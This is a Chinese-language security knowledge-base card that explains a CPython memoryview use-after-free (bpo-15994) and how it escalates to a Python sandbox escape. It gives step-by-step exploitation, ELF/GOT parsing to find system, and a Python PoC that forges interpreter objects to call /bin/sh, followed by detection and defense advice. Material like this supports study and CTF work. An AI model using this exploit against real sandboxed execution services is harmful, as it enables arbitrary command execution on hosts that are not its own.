---
id: binary-pwn-sandbox-escape-cpython-memoryview-bufferedreader-uaf-fake-object
title: CPython memoryview UAF（BufferedReader 缓冲区释放）到任意读写，再伪造 PyTypeObject 调用 system 逃逸 Python 沙箱
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: cpython-memoryview-bufferedreader-uaf-fake-object-rce
aliases:
- Python UAF
- memoryview to freed memory
- BufferedReader readinto UAF
- 伪造 PyByteArrayObject
- tp_getattr system
- CPython 伪造对象
- bpo-15994
affected_versions: Python 3.x（原文称影响所有 Python 3 版本；利用示例针对 64 位 Linux CPython 3.10.4）
tags:
- cpython
- python
- uaf
- memoryview
- fake-object
- sandbox-escape
- pwn
- elf
- got
- pyjail
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V821
  verified_at: '2026-11-15T15:52:47+08:00'
  notes: 已读全文（无图片，images=0）核对：bpo-15994、BufferedReader._bufferedreader_raw_read 用 PyMemoryView_FromBuffer 建视图并调 readinto、del f 后 view 悬垂、cast('P')+list 占位、bytes 内伪造 PyByteArrayObject（ob_bytes/ob_start 指向任意地址）、id(int) 泄漏 tp_dealloc、按 0x1000 回扫 \x7fELF、PT_DYNAMIC→DT_STRTAB/SYMTAB/JMPREL→.rela.plt 找 system、伪造 PyTypeObject 填 vtable 以 tp_getattr/tp_getattro 触发、ob_refcnt=\x2ebin/sh\x00 经 +1 还原、伪造 __import__ 的 PyCFunctionObject 变体均与原文一致。版本按原文标题 every version of Python 3 记 Python 3.x、示例 3.10.4 已注明；未改动。dedup top候选为 QuickJS UAF 与 Python 纯层 pyjail 卡，均不同链；dup-scan未涉及。未执行 exp。
---

## 一句话结论

`io.BufferedReader.read()` 会把内部缓冲区包装成 memoryview 传给底层 `readinto`，若自定义 RawIOBase 把该 memoryview 保存下来，`del` 掉 BufferedReader 后缓冲区被释放而 memoryview 仍指向已释放内存；配合 `cast('P')` 与同长度 list 占位可得到一个可读写任意 PyObject* 的悬垂视图，进而伪造 PyByteArrayObject 实现任意地址读写、解析 ELF 找到 system，再伪造 PyTypeObject 把 `tp_getattr` 指向 system，最终在只能执行 Python 代码的受限沙箱里拿到命令执行。

## 原理

- **UAF 来源**：`BufferedReader` 读取时用内部 char 缓冲区创建 memoryview（`PyMemoryView_FromBuffer`），再调用底层对象的 `readinto(memobj)`。自定义 `io.RawIOBase` 子类在执行 `f.read(1)` 时把传入的 memoryview 存到全局变量，`del f` 释放 BufferedReader 及其缓冲区，但 memoryview 未失效，形成悬垂指针。
- **重占位**：`view.cast('P')` 把视图元素当作指针；`L = [None] * len(view)` 申请同尺寸的指针数组，使 list 的 `ob_item` 大概率落在刚释放的缓冲区上。此时 `view[0] = id(obj)` 即改写 `L[0]`，list 变成了对任意 PyObject* 的读写入口。
- **任意读写**：bytes 对象的数据就内联在 `PyBytesObject.ob_sval`，其内容可控；在 bytes 数据里伪造一个 `PyByteArrayObject`（ob_size/ob_alloc/ob_bytes/ob_start 全部置为攻击者期望的地址与长度），再让 `L[0]` 指向该伪造对象，`L[0][a:b]` 就变成对任意地址的读（写同理）。伪造对象需保留在 `no_gc` 列表里防止回收。
- **定位 system**：泄漏 `id(int)` 得到 `PyLong_Type`，其 `tp_dealloc` 指针落在 Python 二进制内部；按 0x1000 页向下回扫 `\x7fELF` 得到程序基址。解析 ELF：PT_DYNAMIC → DT_STRTAB/DT_SYMTAB/DT_JMPREL，遍历 `.rela.plt`，按 r_info 高 32 位索引 .dynsym，再取 st_name 读 .dynstr 找到符号名 `system`，其 r_offset 即 `system` 的 GOT 项，读出函数指针。
- **控制流劫持**：任意地址写可伪造一个 `PyTypeObject`，把函数指针表（如 `tp_getattr`/`tp_getattro`）全部填成 system 地址；再伪造一个 PyObject，`ob_type` 指向伪 type，`ob_refcnt` 放入字符串 `/bin/sh\0`。Python 调用对象属性时执行 `type->tp_getattr(obj, name)`，第一个参数就是 obj 自身指针，于是 `system("/bin/sh")` 被调用。调用前 refcount 会 +1，因此 `/` 要先减 1 写成 `\x2e`（b'\x2ebin/sh\x00'），incref 后正好还原为 `/bin/sh`。
- **成立前提与边界**：需要目标能执行任意 Python 代码，因此主要用于受限 Python 沙箱/CTF（作者直言常规场景不如直接 `os.system`）；exp 依赖 64 位 Linux、open/io 可用（`io = open.__self__` 可免 import 拿到 `_io`，但 open 被删除时失效）。该缺陷来自长期存在的 CPython issue（bpo-15994），原文称所有 Python 3 版本均受影响。

## 触发条件

- 目标运行 CPython（C 实现）Python 3，攻击者能在其中执行 Python 代码（沙箱、在线执行、受限 pyjail）。
- `open` 或 `io`/`_io` 模块可用（触发 UAF 需要 BufferedReader），且内存分配行为接近 exp 假设（Linux 64 位、同一解释器版本）。
- 进程内可执行任意 PyObject* 读写后，目标未启用会阻断内存破坏的额外防护（如独立进程 + seccomp 只允许有限系统调用时，还需针对沙箱再逃逸）。

## 利用步骤

1. 触发 UAF：定义 `File(io._RawIOBase)`，`readinto` 保存 buf 到全局 `view`；`f = io.BufferedReader(File()); f.read(1); del f`。
2. 占位：`view = view.cast('P'); L = [None]*len(view)`，验证 `view[0] = id('a'); L[0] == 'a'` 即占位成功。
3. 构造任意读：在 bytes 数据中伪造 PyByteArrayObject（refcount、type=id(bytearray)、size、alloc、ob_bytes/ob_start=目标地址），把伪造 bytes 放进 no_gc，令 `view[0] = id(fake_bytes)+32`（指向 ob_sval），随后 `L[0][off:off+n]` 读取任意地址。
4. 泄漏并解析 ELF：读 `id(int)` 对象中 tp_dealloc 指针 → 页对齐向低地址找 ELF 头 → 遍历 PT_DYNAMIC 与 `.rela.plt` 找到 `system` 的 GOT 地址并读出函数指针。
5. 伪造对象执行：伪造 PyTypeObject（函数指针表全填 system）与 PyObject（ob_refcnt=`\x2ebin/sh\x00`，ob_type=伪 type），令 `L[0]` 指向伪对象，访问 `L[0].trigger` 触发 tp_getattr → system("/bin/sh")。
6. 变体（免 __import__）：读 `id(__builtins__)` 的 PyModuleObject → md_def → m_methods 数组找到 `__import__` 的 PyMethodDef，伪造 PyCFunctionObject（type=id(type(len))、m_ml=该 PyMethodDef、m_self=id(__builtins__)），令 `L[0]` 指向它后 `L[0]("os").system(cmd)`，即使 builtins 中的 `__import__` 已被删除也能用。

## PoC

```python
import io

def u64(b): return int.from_bytes(bytes(b[:8]), 'little')
def p64(x): return int(x).to_bytes(8, 'little', signed=False)

class File(io._RawIOBase):
    def readinto(self, buf):
        global view
        view = buf          # 悬垂 memoryview
    def readable(self):
        return True

class Exploit:
    def __init__(self):
        global view
        f = io.BufferedReader(File())
        f.read(1)
        del f               # 释放 BufferedReader 的缓冲区
        view = view.cast('P')
        self.fake_objs = [None] * len(view)   # 用 list 重占位
        self.freed_buffer = view
        self.no_gc = []

    def fake_bytearray(self, addr, size):
        data = b''.join([
            p64(10),                # refcount
            p64(id(bytearray)),     # ob_type
            p64(size), p64(size),   # ob_size / ob_alloc
            p64(addr), p64(addr),   # ob_bytes / ob_start
            p64(0),                 # ob_exports
        ])
        self.no_gc.append(data)     # 防止回收
        self.freed_buffer[0] = id(data) + 32   # bytes.ob_sval
    def leak(self, addr, n):
        self.fake_bytearray(addr, n)
        return self.fake_objs[0][0:n]

# 触发与任意读验证
e = Exploit()
assert e.leak(id(int), 8)            # 可读出 PyLong_Type 头 8 字节

# 伪造 tp_getattr=system 的伪类型与 ob_refcnt='/bin/sh' 的伪对象
def set_rip(system_addr):
    type_obj = p64(0xac1dc0de) + b'X'*0x68 + p64(system_addr)*100
    obj = p64(u64(b'\x2ebin/sh\x00')) + p64(id(type_obj))
    e.no_gc += [type_obj, obj]
    e.freed_buffer[0] = id(obj) + 32
    try:
        e.fake_objs[0].trigger         # → system('/bin/sh')
    except Exception:
        pass
```

- 原文 exp 的完整链在 64 位 Linux CPython 3.10.4 上执行 `/bin/sh` 成功；上述片段保留触发、任意读与伪对象控制流三段核心，ELF 解析（基址回扫、PT_DYNAMIC、.rela.plt 找 system）按原理第 4 点实现即可。

## 变体与关联

- 变体：不劫持 tp_getattr，而是伪造 `__import__` 的 PyCFunctionObject 调 `os.system`（原文第二种思路，依赖 `__builtins__` 模块结构与 `_io` 可用）。
- 关联：普通 Python jail 的 builtins/导入链逃逸见 [[binary-pwn-sandbox-escape-python-set-builtin-fake-import-globals]]、[[binary-pwn-sandbox-escape-python-jail-subclass-traversal]]；本卡不依赖 Python 层对象模型缺陷，而是解释器内存破坏 + 伪造 CPython 结构体。
- 关联：其他伪造解释器对象/字节码的逃逸见 [[binary-pwn-sandbox-escape-lua51-bytecode-forloop-tvalue-fake-closure]]、[[binary-pwn-sandbox-escape-roblox-lua-writable-typetag-private-address]]。
- 边界：open/io 被移除、Python 实现在补丁后不再允许悬垂 memoryview、或沙箱在独立进程 + seccomp 中只允许白名单系统调用时，需结合后续沙箱逃逸步骤；Windows/macOS 或 32 位环境的偏移与 ELF 解析需重写。

## 检测与防御

- 检测（沙箱侧）：Python 代码中出现 `memoryview`/`cast('P')`、保存 `readinto` 传入 buf、`id()` 算术与按页回扫内存、解析 ELF/GOT 的读取模式；进程出现异常内存访问或对自身可执行段的读取。
- 防御：不要仅依赖 Python 层的删除 builtins/禁用 import 来做隔离；用独立低权限进程 + seccomp/容器限制系统调用与文件访问；禁用不必要的 `open`/`io` 能力；及时升级 CPython（关注 bpo-15994 修复情况），并在沙箱内限制可读内存范围（如地址空间隔离）。
- 响应：沙箱逃逸告警后终止进程、审计其读取的解释器内存与执行的外部命令。
